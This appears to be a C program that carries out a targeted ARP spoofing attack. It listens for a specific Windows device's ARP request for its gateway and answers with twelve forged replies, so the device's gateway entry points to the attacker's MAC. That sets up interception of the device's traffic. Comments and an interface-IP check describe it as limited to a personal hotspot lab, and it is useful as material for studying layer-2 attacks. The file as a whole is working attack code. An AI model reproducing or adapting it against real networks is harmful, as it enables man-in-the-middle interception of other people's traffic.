#define _DEFAULT_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <net/if.h>
#include <net/if_arp.h>
#include <netinet/if_ether.h>
#include <netinet/in.h>
#include <poll.h>
#include <signal.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

// Deliberately scoped to a single, user-owned hotspot lab.
// Windows victim: 172.20.10.3 (MAC verified from the capture)
// Actual iPhone gateway: 172.20.10.1
// Ubuntu USB Wi-Fi: 172.20.10.4
#define VICTIM_IP "172.20.10.3"
#define GATEWAY_IP "172.20.10.1"
#define ATTACKER_IP "172.20.10.4"

static const uint8_t victim_mac[6] = {0xe0, 0xc9, 0x32, 0x66, 0x46, 0x4e};
static volatile sig_atomic_t running = 1;

struct arp_frame {
    struct ether_header ethernet;
    struct ether_arp arp;
};
_Static_assert(sizeof(struct arp_frame) == 42, "unexpected Ethernet+ARP size");

static void handle_sigint(int signo) {
    (void)signo;
    running = 0;
}

static double monotonic_seconds(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1.0e9;
}

static bool expected_ipv4_interface(int fd, const char *ifname) {
    struct ifreq req = {0};
    snprintf(req.ifr_name, sizeof(req.ifr_name), "%s", ifname);
    if (ioctl(fd, SIOCGIFADDR, &req) != 0) {
        perror("SIOCGIFADDR");
        return false;
    }
    char ip[INET_ADDRSTRLEN];
    const struct sockaddr_in *sin = (const struct sockaddr_in *)&req.ifr_addr;
    if (!inet_ntop(AF_INET, &sin->sin_addr, ip, sizeof(ip))) {
        perror("inet_ntop");
        return false;
    }
    if (strcmp(ip, ATTACKER_IP) != 0) {
        fprintf(stderr, "Refusing: interface IPv4 is %s, expected %s\n", ip, ATTACKER_IP);
        return false;
    }
    return true;
}

static int get_local_mac(int fd, const char *ifname, uint8_t out[6]) {
    struct ifreq req = {0};
    snprintf(req.ifr_name, sizeof(req.ifr_name), "%s", ifname);
    if (ioctl(fd, SIOCGIFHWADDR, &req) != 0) {
        perror("SIOCGIFHWADDR");
        return -1;
    }
    memcpy(out, req.ifr_hwaddr.sa_data, 6);
    return 0;
}

static int send_once(int fd, int ifindex, const uint8_t local_mac[6],
                     const uint8_t ip_gateway[4], const uint8_t ip_victim[4]) {
    struct arp_frame pkt = {0};
    memcpy(pkt.ethernet.ether_dhost, victim_mac, 6);
    memcpy(pkt.ethernet.ether_shost, local_mac, 6);
    pkt.ethernet.ether_type = htons(ETHERTYPE_ARP);

    pkt.arp.ea_hdr.ar_hrd = htons(ARPHRD_ETHER);
    pkt.arp.ea_hdr.ar_pro = htons(ETHERTYPE_IP);
    pkt.arp.ea_hdr.ar_hln = 6;
    pkt.arp.ea_hdr.ar_pln = 4;
    pkt.arp.ea_hdr.ar_op = htons(ARPOP_REPLY);
    memcpy(pkt.arp.arp_sha, local_mac, 6);
    memcpy(pkt.arp.arp_spa, ip_gateway, 4);
    memcpy(pkt.arp.arp_tha, victim_mac, 6);
    memcpy(pkt.arp.arp_tpa, ip_victim, 4);

    struct sockaddr_ll dst = {0};
    dst.sll_family = AF_PACKET;
    dst.sll_protocol = htons(ETH_P_ARP);
    dst.sll_ifindex = ifindex;
    dst.sll_halen = 6;
    memcpy(dst.sll_addr, victim_mac, 6);
    ssize_t sent = sendto(fd, &pkt, sizeof(pkt), 0,
                          (struct sockaddr *)&dst, sizeof(dst));
    if (sent != (ssize_t)sizeof(pkt)) {
        if (sent < 0) perror("sendto");
        else fprintf(stderr, "partial write: %zd\n", sent);
        return -1;
    }
    return 0;
}

int main(int argc, char **argv) {
    if (argc != 2) {
        fprintf(stderr, "Usage: sudo %s <USB-Wi-Fi-interface>\n", argv[0]);
        return 1;
    }
    const char *ifname = argv[1];
    if (strlen(ifname) >= IFNAMSIZ) {
        fprintf(stderr, "Interface name too long\n");
        return 1;
    }
    unsigned ifindex = if_nametoindex(ifname);
    if (!ifindex) {
        perror("if_nametoindex");
        return 1;
    }
    uint8_t ip_gateway[4], ip_victim[4];
    if (inet_pton(AF_INET, GATEWAY_IP, ip_gateway) != 1 ||
        inet_pton(AF_INET, VICTIM_IP, ip_victim) != 1) {
        fprintf(stderr, "Invalid IP literal\n");
        return 1;
    }
    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (fd < 0) {
        perror("socket (requires CAP_NET_RAW)");
        return 1;
    }
    if (!expected_ipv4_interface(fd, ifname)) {
        close(fd);
        return 1;
    }
    uint8_t local_mac[6];
    if (get_local_mac(fd, ifname, local_mac) != 0) {
        close(fd);
        return 1;
    }
    struct sockaddr_ll local = {0};
    local.sll_family = AF_PACKET;
    local.sll_protocol = htons(ETH_P_ARP);
    local.sll_ifindex = (int)ifindex;
    if (bind(fd, (struct sockaddr *)&local, sizeof(local)) < 0) {
        perror("bind");
        close(fd);
        return 1;
    }
    struct sigaction sa = {0};
    sa.sa_handler = handle_sigint;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);

    printf("[wait] Windows %s must ARP who-has gateway %s (max 20s)\n", VICTIM_IP, GATEWAY_IP);
    printf("[info] This changes ONLY the Windows ARP cache, NOT the hotspot ARP cache.\n");
    fflush(stdout);
    double end_wait = monotonic_seconds() + 20.0;
    bool matched = false;
    while (running && monotonic_seconds() < end_wait) {
        struct pollfd p = {.fd = fd, .events = POLLIN};
        int r = poll(&p, 1, 300);
        if (r < 0) {
            if (errno == EINTR) continue;
            perror("poll");
            break;
        }
        if (r == 0 || !(p.revents & POLLIN)) continue;
        uint8_t buf[2048];
        ssize_t size = recv(fd, buf, sizeof(buf), 0);
        if (size < (ssize_t)sizeof(struct arp_frame)) continue;
        const struct arp_frame *req = (const struct arp_frame *)buf;
        if (ntohs(req->ethernet.ether_type) != ETHERTYPE_ARP ||
            ntohs(req->arp.ea_hdr.ar_hrd) != ARPHRD_ETHER ||
            ntohs(req->arp.ea_hdr.ar_pro) != ETHERTYPE_IP ||
            req->arp.ea_hdr.ar_hln != 6 || req->arp.ea_hdr.ar_pln != 4 ||
            ntohs(req->arp.ea_hdr.ar_op) != ARPOP_REQUEST ||
            memcmp(req->arp.arp_sha, victim_mac, 6) != 0 ||
            memcmp(req->arp.arp_spa, ip_victim, 4) != 0 ||
            memcmp(req->arp.arp_tpa, ip_gateway, 4) != 0) continue;
        matched = true;
        break;
    }
    if (!matched) {
        fprintf(stderr, "[stop] No matching ARP request captured. No spoof reply sent.\n");
        close(fd);
        return 2;
    }

    printf("[recv] Targeted gateway ARP request from owned Windows device\n");
    for (int i = 0; i < 12 && running; ++i) {
        if (send_once(fd, (int)ifindex, local_mac, ip_gateway, ip_victim) != 0) {
            close(fd);
            return 1;
        }
        printf("[sent] reply %d/12: %s -> %02x:%02x:%02x:%02x:%02x:%02x\n",
               i+1, GATEWAY_IP, local_mac[0],local_mac[1],local_mac[2],local_mac[3],local_mac[4],local_mac[5]);
        fflush(stdout);
        struct timespec interval = {.tv_sec = 0, .tv_nsec = 400000000L};
        nanosleep(&interval, NULL);
    }
    printf("[done] Send stopped. Windows administrator must clear gateway ARP cache NOW.\n");
    close(fd);
    return 0;
}

